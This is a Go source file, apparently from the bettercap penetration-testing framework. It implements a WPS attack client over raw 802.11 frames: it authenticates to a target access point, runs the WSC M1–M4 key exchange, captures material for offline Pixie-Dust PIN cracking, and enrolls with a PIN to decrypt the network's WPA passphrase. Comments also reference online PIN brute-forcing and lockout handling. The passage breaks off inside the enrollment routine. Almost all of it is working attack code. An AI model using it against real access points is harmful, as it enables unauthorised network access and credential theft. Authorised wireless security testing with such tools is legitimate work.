package wpa

import (
	"bytes"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/binary"
	"errors"
	"fmt"
	"math/big"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/packets"
	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
)

// WPS (Wi-Fi Protected Setup / WSC) protocol constants.
const (
	WPSNonceLen         = 16
	WPSSecretNonceLen   = 16
	WPSHashLen          = 32
	WPSPSKLen           = 16
	WPSAuthKeyLen       = 32
	WPSKeyWrapKeyLen    = 16
	WPSEmskLen          = 32
	WPSPublicKeyLen     = 192
	WPSAuthenticatorLen = 8
	WPSKwaLen           = 8
	WPSVersion          = 0x10

	// WSC message types.
	WPSMsgM1      = 0x04
	WPSMsgM2      = 0x05
	WPSMsgM3      = 0x07
	WPSMsgM4      = 0x08
	WPSMsgM5      = 0x09
	WPSMsgM6      = 0x0A
	WPSMsgM7      = 0x0B
	WPSMsgM8      = 0x0C
	WPSMsgWscAck  = 0x0D
	WPSMsgWscNack = 0x0E
	WPSMsgWscDone = 0x0F

	// WSC op codes in EAP-WSC expanded headers.
	WSCOpAck  = 0x02
	WSCOpNack = 0x03
	WSCOpMsg  = 0x04
	WSCOpDone = 0x05

	// EAP-WSC uses EAP Expanded with the Wi-Fi Alliance vendor id and type.
	eapExpandedType = 0xFE
)

var (
	// ErrWPSRejectedFirstHalf is returned by Enroll when the AP rejects the
	// first half of the WPS PIN (WSC NACK after M4 or no M5).
	ErrWPSRejectedFirstHalf = errors.New("WPS PIN first half rejected")
	// ErrWPSRejectedSecondHalf is returned by Enroll when the AP rejects the
	// second half of the WPS PIN (WSC NACK after M6 or no M7).
	ErrWPSRejectedSecondHalf = errors.New("WPS PIN second half rejected")
	// ErrWPSSetupLocked is returned when the AP reports its WPS setup is
	// locked (usually after too many failed PIN attempts).
	ErrWPSSetupLocked = errors.New("WPS AP setup locked")
	// ErrWPSPINNotFound is returned by BrutePIN when the whole numeric PIN
	// space was exhausted without the AP accepting a PIN.
	ErrWPSPINNotFound = errors.New("WPS PIN not found after exhaustive online search")
)

var (
	wfaVendorID   = []byte{0x00, 0x37, 0x2A}
	wfaVendorType = []byte{0x00, 0x00, 0x00, 0x01}

	// LLC/SNAP header for EAPOL over 802.11 data frames.
	llcSnapEAPOL = []byte{0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E}

	// WPS_REGISTRAR_TAG: Wi-Fi Protected Setup IE requesting the Registrar
	// role in an association request, as sent by reaver.
	WPSRegistrarIE = []byte{
		0xdd, 0x0e,
		0x00, 0x50, 0xf2, 0x04,
		0x10, 0x4a, 0x00, 0x01, 0x10, // Version 1.0
		0x10, 0x3a, 0x00, 0x01, 0x02, // Request Type: Registrar
	}

	// WFA registrar identity string sent in the EAP-Response/Identity.
	wfaRegistrarIdentity = []byte("WFA-SimpleConfig-Registrar-1-0")

	// DH group 5 (1536-bit MODP group, RFC 3526), used by WPS.
	wpsDHPrime, _ = new(big.Int).SetString(
		"FFFFFFFFFFFFFFFFC90FDAA22168C234C4C6628B80DC1CD1"+
			"29024E088A67CC74020BBEA63B139B22514A08798E3404DD"+
			"EF9519B3CD3A431B302B0A6DF25F14374FE1356D6D51C245"+
			"E485B576625E7EC6F44C42E9A637ED6B0BFF5CB6F406B7ED"+
			"EE386BFB5A899FA5AE9F24117C4B1FE649286651ECE45B3D"+
			"C2007CB8A163BF0598DA48361C55D39A69163FA8FD24CF5F"+
			"83655D23DCA3AD961C62F356208552BB9ED529077096966D"+
			"670C354E4ABC9804F1746C08CA237327FFFFFFFFFFFFFFFF", 16)
	wpsDHGenerator = big.NewInt(2)
)

// WPS attribute identifiers (IEEE 802.11 / Wi-Fi Simple Config).
const (
	attrAssocState     = 0x1002
	attrAuthType       = 0x1003
	attrAuthTypeFlags  = 0x1004
	attrAuthenticator  = 0x1005
	attrConfigMethods  = 0x1008
	attrConfigError    = 0x1009
	attrConnTypeFlags  = 0x100D
	attrEncrType       = 0x100F
	attrEncrTypeFlags  = 0x1010
	attrDevName        = 0x1011
	attrDevPasswordID  = 0x1012
	attrEHash1         = 0x1014
	attrEHash2         = 0x1015
	attrESNonce1       = 0x1016
	attrESNonce2       = 0x1017
	attrEncrSettings   = 0x1018
	attrEnrolleeNonce  = 0x101A
	attrKeyWrapAuth    = 0x101E
	attrMACAddr        = 0x1020
	attrManufacturer   = 0x1021
	attrMsgType        = 0x1022
	attrModelName      = 0x1023
	attrModelNumber    = 0x1024
	attrNetworkKey     = 0x1027
	attrOSVersion      = 0x102D
	attrPublicKey      = 0x1032
	attrRegistrarNonce = 0x1039
	attrRFBands        = 0x103C
	attrRHash1         = 0x103D
	attrRHash2         = 0x103E
	attrRSNonce1       = 0x103F
	attrRSNonce2       = 0x1040
	attrSerialNumber   = 0x1042
	attrSSID           = 0x1045
	attrWPSState       = 0x1044
	attrUUIDE          = 0x1047
	attrUUIDR          = 0x1048
	attrVersion        = 0x104A
	attrPrimaryDevType = 0x1054
)

func wpsAttr(id uint16, value []byte) []byte {
	out := make([]byte, 4+len(value))
	binary.BigEndian.PutUint16(out[0:2], id)
	binary.BigEndian.PutUint16(out[2:4], uint16(len(value)))
	copy(out[4:], value)
	return out
}

func parseWPSAttrs(data []byte) (map[uint16][]byte, error) {
	attrs := make(map[uint16][]byte)
	for len(data) > 0 {
		if len(data) < 4 {
			return nil, errors.New("truncated WPS attribute header")
		}
		id := binary.BigEndian.Uint16(data[0:2])
		n := int(binary.BigEndian.Uint16(data[2:4]))
		data = data[4:]
		if n > len(data) {
			return nil, fmt.Errorf("truncated WPS attribute %#04x", id)
		}
		attrs[id] = data[:n]
		data = data[n:]
	}
	return attrs, nil
}

func wpsMessageType(f *wpsEAPFrame) byte {
	if f == nil || f.opcode != WSCOpMsg || len(f.wsc) == 0 {
		return 0
	}
	attrs, err := parseWPSAttrs(f.wsc)
	if err != nil {
		return 0
	}
	if v := attrs[attrMsgType]; len(v) == 1 {
		return v[0]
	}
	return 0
}

func wpsConfigError(raw []byte) (uint16, bool) {
	attrs, err := parseWPSAttrs(raw)
	if err != nil {
		return 0, false
	}
	if v := attrs[attrConfigError]; len(v) == 2 {
		return binary.BigEndian.Uint16(v), true
	}
	return 0, false
}

func hmacSHA256(key, data []byte) []byte {
	h := hmac.New(sha256.New, key)
	h.Write(data)
	return h.Sum(nil)
}

// wpsKDF is the NIST SP 800-56A KDF with SHA-256 used by WPS.
func wpsKDF(key []byte, label []byte, length int) []byte {
	out := make([]byte, 0, length+sha256.Size)
	buf := make([]byte, 0, 4+len(label)+4)
	counter := uint32(1)
	for len(out) < length {
		buf = buf[:0]
		buf = binary.BigEndian.AppendUint32(buf, counter)
		buf = append(buf, label...)
		buf = binary.BigEndian.AppendUint32(buf, uint32(length*8))
		out = append(out, hmacSHA256(key, buf)...)
		counter++
	}
	return out[:length]
}

// deriveWPSKeys computes DHKey, KDK, AuthKey, KeyWrapKey and EMSK from the DH
// shared secret and the two nonces.
func deriveWPSKeys(shared, eNonce, bssid, rNonce []byte) (authKey, keyWrapKey []byte, err error) {
	// WPS pads the DH shared secret to 192 bytes, big-endian.
	if len(shared) > WPSPublicKeyLen {
		shared = shared[len(shared)-WPSPublicKeyLen:]
	} else if len(shared) < WPSPublicKeyLen {
		padded := make([]byte, WPSPublicKeyLen)
		copy(padded[WPSPublicKeyLen-len(shared):], shared)
		shared = padded
	}
	dhKey := sha256.Sum256(shared)
	kdkInput := append(append(append([]byte{}, eNonce...), bssid...), rNonce...)
	kdk := hmacSHA256(dhKey[:], kdkInput)
	keys := wpsKDF(kdk, []byte("Wi-Fi Easy and Secure Key Derivation"),
		WPSAuthKeyLen+WPSKeyWrapKeyLen+WPSEmskLen)
	return keys[:WPSAuthKeyLen], keys[WPSAuthKeyLen : WPSAuthKeyLen+WPSKeyWrapKeyLen], nil
}

func randBytes(n int) ([]byte, error) {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return nil, err
	}
	return b, nil
}

func padPK(b []byte) []byte {
	if len(b) >= WPSPublicKeyLen {
		return b[len(b)-WPSPublicKeyLen:]
	}
	out := make([]byte, WPSPublicKeyLen)
	copy(out[WPSPublicKeyLen-len(b):], b)
	return out
}

// buildWPSDHKeypair generates a WPS DH key pair and returns the private key and
// the 192-byte big-endian public key.
func buildWPSDHKeypair() (*big.Int, []byte, error) {
	// private in [2, p-2]
	limit := new(big.Int).Sub(wpsDHPrime, big.NewInt(3))
	n, err := rand.Int(rand.Reader, limit)
	if err != nil {
		return nil, nil, err
	}
	priv := n.Add(n, big.NewInt(2))
	pub := new(big.Int).Exp(wpsDHGenerator, priv, wpsDHPrime)
	return priv, padPK(pub.Bytes()), nil
}

func wpsSharedSecret(peerPub []byte, priv *big.Int) []byte {
	peer := new(big.Int).SetBytes(peerPub)
	shared := new(big.Int).Exp(peer, priv, wpsDHPrime)
	return padPK(shared.Bytes())
}

// aesCBCEncrypt encrypts plaintext with AES-128-CBC, PKCS#5 padding and a
// random IV, returning IV || ciphertext.
func aesCBCEncrypt(key, plain []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	padLen := aes.BlockSize - len(plain)%aes.BlockSize
	padded := append(append([]byte{}, plain...), bytes.Repeat([]byte{byte(padLen)}, padLen)...)
	iv, err := randBytes(aes.BlockSize)
	if err != nil {
		return nil, err
	}
	out := make([]byte, aes.BlockSize+len(padded))
	copy(out, iv)
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(out[aes.BlockSize:], padded)
	return out, nil
}

// aesCBCDecrypt decrypts IV || ciphertext with AES-128-CBC and strips the
// PKCS#5 padding.
func aesCBCDecrypt(key, data []byte) ([]byte, error) {
	if len(data) < 2*aes.BlockSize || len(data)%aes.BlockSize != 0 {
		return nil, errors.New("invalid WPS encrypted settings length")
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	iv := data[:aes.BlockSize]
	out := make([]byte, len(data)-aes.BlockSize)
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(out, data[aes.BlockSize:])
	pad := int(out[len(out)-1])
	if pad == 0 || pad > aes.BlockSize || pad > len(out) {
		return nil, errors.New("invalid WPS PKCS#5 pad")
	}
	for i := len(out) - pad; i < len(out); i++ {
		if out[i] != byte(pad) {
			return nil, errors.New("invalid WPS PKCS#5 padding bytes")
		}
	}
	return out[:len(out)-pad], nil
}

// WPSCapture is the material captured from an Enrollee (M1 and M3), enough to
// run offline Pixie-Dust PIN recovery.
type WPSCapture struct {
	BSSID   net.HardwareAddr
	ESSID   string
	PKE     []byte
	PKR     []byte
	ENonce  []byte
	RNonce  []byte
	AuthKey []byte
	EHash1  []byte
	EHash2  []byte
	M1Raw   []byte
	M3Raw   []byte
	DevPwID uint16
}

// WPSResult is returned by Enroll: the WPS PIN was accepted and the AP's
// settings were decrypted from M7.
type WPSResult struct {
	PIN      string
	SSID     string
	PSK      string
	AuthType uint16
	EncrType uint16
}

// WPSClient speaks WPS over raw 802.11 frames through a Transport, like Client.
type WPSClient struct {
	STA        net.HardwareAddr
	Tx         Transport
	BSSID      net.HardwareAddr
	ESSID      string
	SecurityIE []byte
	Log        func(format string, args ...any)

	seq uint16
}

func (c *WPSClient) debug(format string, args ...any) {
	if c.Log != nil {
		c.Log(format, args...)
	}
}

func (c *WPSClient) nextSeq() uint16 {
	c.seq++
	return c.seq
}

func (c *WPSClient) send(err error, frame []byte) error {
	if err != nil {
		return err
	}
	c.debug("wps: tx frame len=%d", len(frame))
	return c.Tx.Send(frame)
}

func (c *WPSClient) drain() {
	for {
		select {
		case <-c.Tx.Frames():
		default:
			return
		}
	}
}

func (c *WPSClient) wait(ctx context.Context, timeout time.Duration, match func(pkt gopacket.Packet, dot11 *layers.Dot11) (bool, error)) error {
	timer := time.NewTimer(timeout)
	defer timer.Stop()
	for {
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-timer.C:
			return errTimeout
		case pkt, ok := <-c.Tx.Frames():
			if !ok {
				return errChanClosed
			}
			ok, _, dot11 := packets.Dot11Parse(pkt)
			if !ok {
				continue
			}
			// Only accept frames from the target AP addressed to our STA.
			if !bytes.Equal(dot11.Address2, c.BSSID) || !bytes.Equal(dot11.Address1, c.STA) {
				continue
			}
			if dot11.Type == layers.Dot11TypeMgmtDeauthentication || dot11.Type == layers.Dot11TypeMgmtDisassociation {
				return errDeauth
			}
			c.debug("wps: rx from AP type=%v len=%d", dot11.Type, len(pkt.Data()))
			if done, err := match(pkt, dot11); done || err != nil {
				return err
			}
		}
	}
}

func (c *WPSClient) authenticate(ctx context.Context, timeout time.Duration) error {
	c.debug("wps: authenticating to %s as %s", c.BSSID, c.STA)
	for retry := 0; retry < 2; retry++ {
		if err := c.send(packets.NewDot11Authentication(c.STA, c.BSSID, layers.Dot11AlgorithmOpen, 1, nil, c.nextSeq())); err != nil {
			return err
		}
		err := c.wait(ctx, timeout, func(pkt gopacket.Packet, dot11 *layers.Dot11) (bool, error) {
			ok, auth := packets.Dot11ParseAuthFrame(pkt, dot11, c.BSSID, c.STA)
			if !ok || auth.Transaction != 2 {
				return false, nil
			}
			if auth.Status != layers.Dot11StatusSuccess {
				return true, fmt.Errorf("%w: WPS authentication status %v", errRejected, auth.Status)
			}
			return true, nil
		})
		if err == nil {
			c.debug("wps: authenticated to %s", c.BSSID)
			return nil
		}
		if !errors.Is(err, errTimeout) && !errors.Is(err, errDeauth) {
			return err
		}
	}
	return errTimeout
}

func (c *WPSClient) associate(ctx context.Context, timeout time.Duration) error {
	ies := append([]byte{}, c.SecurityIE...)
	ies = append(ies, WPSRegistrarIE...)
	for retry := 0; retry < 2; retry++ {
		if err := c.send(packets.NewDot11AssociationRequestEx(c.STA, c.BSSID, c.ESSID, c.nextSeq(), ies)); err != nil {
			return err
		}
		err := c.wait(ctx, timeout, func(pkt gopacket.Packet, dot11 *layers.Dot11) (bool, error) {
			ok, status, aid := packets.Dot11ParseAssocResp(pkt, dot11, c.BSSID, c.STA)
			if !ok {
				return false, nil
			}
			if status != layers.Dot11StatusSuccess {
				return true, fmt.Errorf("%w: WPS association status %v", errRejected, status)
			}
			c.debug("wps: associated to %s (aid 0x%x)", c.BSSID, aid)
			return true, nil
		})
		if err == nil {
			return nil
		}
		if !errors.Is(err, errTimeout) && !errors.Is(err, errDeauth) {
			return err
		}
	}
	return errTimeout
}

// sendEAPOL wraps an EAPOL PDU in an 802.11 data frame (ToDS) and transmits it.
func (c *WPSClient) sendEAPOL(pdu []byte) error {
	return c.send(packets.NewDot11EAPOLFrame(c.STA, c.BSSID, c.nextSeq(), pdu))
}

func (c *WPSClient) sendEAPOLStart() error {
	// EAPOL v1, Start (type 1), length 0
	return c.sendEAPOL([]byte{1, 1, 0, 0})
}

func (c *WPSClient) sendIdentity(eapID uint8) error {
	eap := make([]byte, 5+len(wfaRegistrarIdentity))
	eap[0] = 2 // EAP Response
	eap[1] = eapID
	binary.BigEndian.PutUint16(eap[2:4], uint16(len(eap)))
	eap[4] = 1 // EAP Identity
	copy(eap[5:], wfaRegistrarIdentity)
	pdu := []byte{1, 0, 0, 0}
	binary.BigEndian.PutUint16(pdu[2:4], uint16(len(eap)))
	pdu = append(pdu, eap...)
	return c.sendEAPOL(pdu)
}

func (c *WPSClient) sendWSC(eapID uint8, opcode byte, wsc []byte) error {
	payload := make([]byte, 0, 9+len(wsc))
	payload = append(payload, wfaVendorID...)
	payload = append(payload, wfaVendorType...)
	payload = append(payload, opcode, 0x00)
	payload = append(payload, wsc...)

	eap := make([]byte, 5+len(payload))
	eap[0] = 2 // EAP Response
	eap[1] = eapID
	binary.BigEndian.PutUint16(eap[2:4], uint16(len(eap)))
	eap[4] = eapExpandedType
	copy(eap[5:], payload)

	pdu := []byte{1, 0, 0, 0}
	binary.BigEndian.PutUint16(pdu[2:4], uint16(len(eap)))
	pdu = append(pdu, eap...)
	return c.sendEAPOL(pdu)
}

type wpsEAPFrame struct {
	code     uint8
	id       uint8
	typ      uint8
	identity bool
	opcode   byte
	flags    byte
	wsc      []byte
}

func parseWPSEAPOL(payload []byte) (*wpsEAPFrame, bool) {
	idx := bytes.Index(payload, llcSnapEAPOL)
	if idx < 0 {
		return nil, false
	}
	eapol := payload[idx+len(llcSnapEAPOL):]
	if len(eapol) < 4 || eapol[1] != 0 { // EAP Packet
		return nil, false
	}
	plen := int(binary.BigEndian.Uint16(eapol[2:4]))
	if plen < 4 || 4+plen > len(eapol) {
		return nil, false
	}
	eap := eapol[4 : 4+plen]
	if len(eap) < 5 {
		return nil, false
	}
	elen := int(binary.BigEndian.Uint16(eap[2:4]))
	if elen < 5 || elen > len(eap) {
		return nil, false
	}
	f := &wpsEAPFrame{code: eap[0], id: eap[1], typ: eap[4]}
	switch f.typ {
	case 1: // Identity
		f.identity = true
	case eapExpandedType:
		data := eap[5:elen]
		if len(data) < 8 || !bytes.Equal(data[:3], wfaVendorID) || !bytes.Equal(data[3:7], wfaVendorType) {
			return nil, false
		}
		if len(data) < 9 {
			return nil, false
		}
		f.opcode = data[7]
		f.flags = data[8]
		f.wsc = data[9:]
	}
	return f, true
}

func (c *WPSClient) waitEAP(ctx context.Context, timeout time.Duration, match func(f *wpsEAPFrame) bool) (*wpsEAPFrame, error) {
	var found *wpsEAPFrame
	err := c.wait(ctx, timeout, func(pkt gopacket.Packet, dot11 *layers.Dot11) (bool, error) {
		if dot11.Type != layers.Dot11TypeData && dot11.Type != layers.Dot11TypeDataQOSData {
			return false, nil
		}
		f, ok := parseWPSEAPOL(pkt.Data())
		if !ok || f.code != 1 || !match(f) {
			return false, nil
		}
		found = f
		return true, nil
	})
	return found, err
}

// wpsSession holds the state after M1/M2/M3, allowing M4..M7 enrollment.
type wpsSession struct {
	c          *WPSClient
	priv       *big.Int
	capture    *WPSCapture
	keyWrapKey []byte
	eapID      uint8
	lastMsg    []byte
	pin        string
	psk1       []byte
	psk2       []byte
	rS1        []byte
	rS2        []byte
}

// Capture runs the WPS Registrar exchange up to M3 and returns the captured
// values for offline PIN recovery. The session is deauthenticated on return.
func (c *WPSClient) Capture(ctx context.Context, timeout time.Duration) (*WPSCapture, error) {
	s, err := c.start(ctx, timeout)
	if err != nil {
		return nil, err
	}
	defer c.deauthenticate()
	return s.capture, nil
}

// ValidateWPSPIN checks a WPS PIN: empty (the special empty PIN) or 8 digits.
func ValidateWPSPIN(pin string) error {
	if pin == "" {
		return nil
	}
	if len(pin) != 8 {
		return fmt.Errorf("invalid WPS PIN %q: expected 8 digits", pin)
	}
	for _, r := range pin {
		if r < '0' || r > '9' {
			return fmt.Errorf("invalid WPS PIN %q: expected 8 digits", pin)
		}
	}
	return nil
}

// Enroll runs the full WPS Registrar exchange (M1..M8) with a known PIN and
// returns the AP credentials decrypted from M7.
func (c *WPSClient) Enroll(ctx context.Context, pin string, timeout time.Duration) (*WPSResult, error) {
	if err := ValidateWPSPIN(pin); err != nil {
		return nil, err
	}
	s, err := c.start(ctx, timeout)
	if err != nil {
		return nil, err
	}
	defer c.deauthenticate()
	return s.enroll(ctx, pin, timeout)
}

func (c *WPSClient) deauthenticate() {
	if err, frame := packets.NewDot11Deauth(c.BSSID, c.STA, c.BSSID, c.nextSeq()); err == nil {
		_ = c.Tx.Send(frame)
	}
}

// start authenticates, associates and completes M1/M2/M3 of the WPS
// registration protocol.
func (c *WPSClient) start(ctx context.Context, timeout time.Duration) (*wpsSession, error) {
	c.drain()
	if err := c.authenticate(ctx, timeout); err != nil {
		return nil, err
	}
	if err := c.associate(ctx, timeout); err != nil {
		return nil, err
	}

	// EAPOL-Start -> EAP-Request/Identity
	if err := c.sendEAPOLStart(); err != nil {
		return nil, err
	}
	idReq, err := c.waitEAP(ctx, timeout, func(f *wpsEAPFrame) bool { return f.identity })
	if err != nil {
		return nil, fmt.Errorf("no EAP identity request: %w", err)
	}
	if err := c.sendIdentity(idReq.id); err != nil {
		return nil, err
	}

	// EAP-Request Expanded WSC M1
	m1F, err := c.waitEAP(ctx, timeout, func(f *wpsEAPFrame) bool { return wpsMessageType(f) == WPSMsgM1 })
	if err != nil {
		return nil, fmt.Errorf("no WSC M1: %w", err)
	}
	attrs, err := parseWPSAttrs(m1F.wsc)
	if err != nil {
		return nil, err
	}
	if msgType := attrs[attrMsgType]; len(msgType) != 1 || msgType[0] != WPSMsgM1 {
		return nil, fmt.Errorf("expected WSC M1, got message %v", msgType)
	}
	pke := attrs[attrPublicKey]
	enonce := attrs[attrEnrolleeNonce]
	if len(pke) != WPSPublicKeyLen || len(enonce) != WPSNonceLen {
		return nil, fmt.Errorf("invalid WSC M1 public key/nonce (%d/%d)", len(pke), len(enonce))
	}

	priv, pkr, err := buildWPSDHKeypair()
	if err != nil {
		return nil, err
	}
	rnonce, err := randBytes(WPSNonceLen)
	if err != nil {
		return nil, err
	}
	shared := wpsSharedSecret(pke, priv)
	authKey, keyWrapKey, err := deriveWPSKeys(shared, enonce, c.BSSID, rnonce)
	if err != nil {
		return nil, err
	}

	// Build M2 and its 8-byte Authenticator over M1 || M2-without-Authenticator.
	uuidR, err := randBytes(16)
	if err != nil {
		return nil, err
	}
	var m2 []byte
	m2 = append(m2, wpsAttr(attrVersion, []byte{WPSVersion})...)
	m2 = append(m2, wpsAttr(attrMsgType, []byte{WPSMsgM2})...)
	m2 = append(m2, wpsAttr(attrEnrolleeNonce, enonce)...)
	m2 = append(m2, wpsAttr(attrRegistrarNonce, rnonce)...)
	m2 = append(m2, wpsAttr(attrUUIDR, uuidR)...)
	m2 = append(m2, wpsAttr(attrPublicKey, pkr)...)
	m2 = append(m2, wpsAttr(attrAuthTypeFlags, []byte{0x00, 0x3F})...)
	m2 = append(m2, wpsAttr(attrEncrTypeFlags, []byte{0x00, 0x0F})...)
	m2 = append(m2, wpsAttr(attrConnTypeFlags, []byte{0x01})...)
	m2 = append(m2, wpsAttr(attrConfigMethods, []byte{0x00, 0x08})...)
	m2 = append(m2, wpsAttr(attrManufacturer, []byte("bettercap"))...)
	m2 = append(m2, wpsAttr(attrModelName, []byte("bettercap"))...)
	m2 = append(m2, wpsAttr(attrModelNumber, []byte("1"))...)
	m2 = append(m2, wpsAttr(attrSerialNumber, []byte("1"))...)
	m2 = append(m2, wpsAttr(attrPrimaryDevType, []byte{0x00, 0x01, 0x00, 0x50, 0xF2, 0x04, 0x00, 0x01})...)
	m2 = append(m2, wpsAttr(attrDevName, []byte("bettercap"))...)
	m2 = append(m2, wpsAttr(attrRFBands, []byte{0x01})...)
	m2 = append(m2, wpsAttr(attrAssocState, []byte{0x00, 0x00})...)
	m2 = append(m2, wpsAttr(attrConfigError, []byte{0x00, 0x00})...)
	devPwID := uint16(0)
	if v := attrs[attrDevPasswordID]; len(v) == 2 {
		devPwID = binary.BigEndian.Uint16(v)
	}
	m2 = append(m2, wpsAttr(attrDevPasswordID, []byte{byte(devPwID >> 8), byte(devPwID)})...)
	m2 = append(m2, wpsAttr(attrOSVersion, []byte{0x01, 0x00, 0x02, 0x00})...)
	m2Auth := hmacSHA256(authKey, append(append([]byte{}, m1F.wsc...), m2...))[:WPSAuthenticatorLen]
	m2 = append(m2, wpsAttr(attrAuthenticator, m2Auth)...)

	if err := c.sendWSC(m1F.id, WSCOpMsg, m2); err != nil {
		return nil, err
	}

	// EAP-Request Expanded WSC M3 (or NACK)
	m3F, err := c.waitEAP(ctx, timeout, func(f *wpsEAPFrame) bool {
		return f.opcode == WSCOpNack || wpsMessageType(f) == WPSMsgM3
	})
	if err != nil {
		return nil, fmt.Errorf("no WSC M3: %w", err)
	}
	if m3F.opcode == WSCOpNack {
		if code, ok := wpsConfigError(m3F.wsc); ok {
			if code == 15 {
				return nil, fmt.Errorf("%w (config error %d after M2)", ErrWPSSetupLocked, code)
			}
			return nil, fmt.Errorf("WPS AP sent NACK after M2 (config error %d)", code)
		}
		return nil, errors.New("WPS AP sent NACK after M2")
	}
	if err := checkWPSAuthenticator(m2, m3F.wsc, authKey); err != nil {
		return nil, fmt.Errorf("WSC M3: %w", err)
	}
	m3Attrs, err := parseWPSAttrs(m3F.wsc)
	if err != nil {
		return nil, err
	}
	if msgType := m3Attrs[attrMsgType]; len(msgType) != 1 || msgType[0] != WPSMsgM3 {
		return nil, fmt.Errorf("expected WSC M3, got message %v", msgType)
	}
	ehash1, ehash2 := m3Attrs[attrEHash1], m3Attrs[attrEHash2]
	if len(ehash1) != WPSHashLen || len(ehash2) != WPSHashLen {
		return nil, fmt.Errorf("invalid WSC M3 hashes (%d/%d)", len(ehash1), len(ehash2))
	}

	cap := &WPSCapture{
		BSSID:   append(net.HardwareAddr{}, c.BSSID...),
		ESSID:   c.ESSID,
		PKE:     append([]byte{}, pke...),
		PKR:     append([]byte{}, pkr...),
		ENonce:  append([]byte{}, enonce...),
		RNonce:  append([]byte{}, rnonce...),
		AuthKey: append([]byte{}, authKey...),
		EHash1:  append([]byte{}, ehash1...),
		EHash2:  append([]byte{}, ehash2...),
		M1Raw:   append([]byte{}, m1F.wsc...),
		M3Raw:   append([]byte{}, m3F.wsc...),
		DevPwID: devPwID,
	}
	return &wpsSession{
		c:          c,
		priv:       priv,
		capture:    cap,
		keyWrapKey: append([]byte{}, keyWrapKey...),
		eapID:      m3F.id,
		lastMsg:    append([]byte{}, m3F.wsc...),
	}, nil
}

func wpsEncryptSettings(plain, keyWrapKey []byte) ([]byte, error) {
	return aesCBCEncrypt(keyWrapKey, plain)
}

func buildPlainSettings(attrID uint16, value, authKey []byte) []byte {
	plain := wpsAttr(attrID, value)
	kwa := hmacSHA256(authKey, plain)[:WPSKwaLen]
	plain = append(plain, wpsAttr(attrKeyWrapAuth, kwa)...)
	return plain
}

func verifyKWA(plain []byte, authKey []byte) error {
	// KeyWrapAuth is the last attribute.
	if len(plain) < 4+WPSKwaLen {
		return errors.New("WPS encrypted settings missing key wrap authenticator")
	}
	attr := plain[len(plain)-4-WPSKwaLen:]
	if binary.BigEndian.Uint16(attr[0:2]) != attrKeyWrapAuth || int(binary.BigEndian.Uint16(attr[2:4])) != WPSKwaLen {
		return errors.New("invalid WPS key wrap authenticator attribute")
	}
	want := hmacSHA256(authKey, plain[:len(plain)-4-WPSKwaLen])[:WPSKwaLen]
	if !hmac.Equal(want, attr[4:]) {
		return errors.New("invalid WPS key wrap authenticator")
	}
	return nil
}

func verifyWPSAuthenticator(raw []byte, authKey []byte) error {
	if len(raw) < 4+WPSAuthenticatorLen {
		return errors.New("WPS message missing Authenticator")
	}
	attr := raw[len(raw)-4-WPSAuthenticatorLen:]
	if binary.BigEndian.Uint16(attr[0:2]) != attrAuthenticator || int(binary.BigEndian.Uint16(attr[2:4])) != WPSAuthenticatorLen {
		return errors.New("invalid WPS Authenticator attribute")
	}
	return nil
}

func checkWPSAuthenticator(prevRaw, curRaw, authKey []byte) error {
	if err := verifyWPSAuthenticator(curRaw, authKey); err != nil {
		return err
	}
	got := curRaw[len(curRaw)-WPSAuthenticatorLen:]
	prefix := curRaw[:len(curRaw)-4-WPSAuthenticatorLen]
	want := hmacSHA256(authKey, append(append([]byte{}, prevRaw...), prefix...))[:WPSAuthenticatorLen]
	if !hmac.Equal(want, got) {
		return errors.New("invalid WPS Authenticator")
	}
	return nil
}

func (s *wpsSession) enroll(ctx context.Context, pin string, timeout time.Duration) (*WPSResult, error) {
	c := s.c
	authKey := s.capture.AuthKey
	keyWrapKey := s.keyWrapKey

	// PSK1/PSK2 derived from the two PIN halves; the special empty PIN uses
	// HMAC(AuthKey, "") for both halves.
	if pin == "" {
		empty := hmacSHA256(authKey, nil)[:WPSPSKLen]
		s.psk1, s.psk2 = empty, empty
	} else {
		s.psk1 = hmacSHA256(authKey, []byte(pin[:4]))[:WPSPSKLen]
		s.psk2 = hmacSHA256(authKey, []byte(pin[4:]))[:WPSPSKLen]
	}
	s.pin = pin
	var err error
	if s.rS1, err = randBytes(WPSSecretNonceLen); err != nil {
		return nil, err
	}
	if s.rS2, err = randBytes(WPSSecretNonceLen); err != nil {
		return nil, err
	}

	// R-Hash1/2 = HMAC_AuthKey(R-S1/R-S2 || PSK1/PSK2 || PKE || PKR)
	rh1Input := append(append(append(append([]byte{}, s.rS1...), s.psk1...), s.capture.PKE...), s.capture.PKR...)
	rh2Input := append(append(append(append([]byte{}, s.rS2...), s.psk2...), s.capture.PKE...), s.capture.PKR...)
	rh1 := hmacSHA256(authKey, rh1Input)
	rh2 := hmacSHA256(authKey, rh2Input)

	// M4: R-SNonce1 encrypted + KeyWrapAuth + R-Hash1/2
	plain4 := buildPlainSettings(attrRSNonce1, s.rS1, authKey)
	enc4, err := wpsEncryptSettings(plain4, keyWrapKey)
	if err != nil {
		return nil, err
	}
	var m4 []byte
	m4 = append(m4, wpsAttr(attrVersion, []byte{WPSVersion})...)
	m4 = append(m4, wpsAttr(attrMsgType, []byte{WPSMsgM4})...)
	m4 = append(m4, wpsAttr(attrEnrolleeNonce, s.capture.ENonce)...)
	m4 = append(m4, wpsAttr(attrRHash1, rh1)...)
	m4 = append(m4, wpsAttr(attrRHash2, rh2)...)
	m4 = append(m4, wpsAttr(attrEncrSettings, enc4)...)
	m4Auth := hmacSHA256(authKey, append(append([]byte{}, s.lastMsg...), m4...))[:WPSAuthenticatorLen]
	m4 = append(m4, wpsAttr(attrAuthenticator, m4Auth)...)
	if err := c.sendWSC(s.eapID, WSCOpMsg, m4); err != nil {
		return nil, err
	}

	// M5 from AP: verify, decrypt, save E-SNonce1.
	m5F, err := c.waitEAP(ctx, timeout, func(f *wpsEAPFrame) bool {
		return f.opcode == WSCOpNack || wpsMessageType(f) == WPSMsgM5
	})
	if err != nil {
		if ctx.Err() != nil {
